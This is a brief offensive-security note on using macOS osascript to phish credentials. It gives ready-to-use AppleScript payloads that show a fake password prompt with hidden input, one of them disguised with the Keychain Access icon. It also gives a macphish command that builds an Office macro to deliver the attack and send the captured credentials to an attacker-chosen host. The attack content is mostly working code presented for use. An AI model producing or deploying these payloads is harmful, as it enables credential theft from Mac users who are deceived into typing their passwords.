# Osascript
Osascript is an utility installed in every Mac that executes applescript scripts. While system events are blocked , attackers still have full access to the dialog functions allowing them to create dialogs, input text boxes, buttons, obtain system information and read the system clipboard. Attackers can abuse this functionality to launch phishing attacks against users capturing their keystrokes and using network resources to exfiltrate the captured information.

## Phishing with osascript

We can attempt credential phishing with some help of osascript. For example, an Applescript payload to generate an input box that asks for credentials:

    do shell script "/usr/bin/osascript -e 'display dialog \"eaea\" & return & return default answer \"\" with icon caution with hidden answer with title \"eaeaeaeaea\"'"

If we are targeting Office 2016 users, we can use custom icons:

    do shell script "/usr/bin/osascript -e 'display dialog \"eaea\" & return & return default answer \"\" with icon file \"Applications:Utilities:Keychain Access.app:Contents:Resources:AppIcon.icns\" with hidden answer with title \"eaeaeaeaea\"'"

### Generating the payloads with macphish

Macphish can generate an Office macro that works for versions 2011 and 2016 that implements this credential phishing attack. 

    $./macphish.py -lh <host> -m -a creds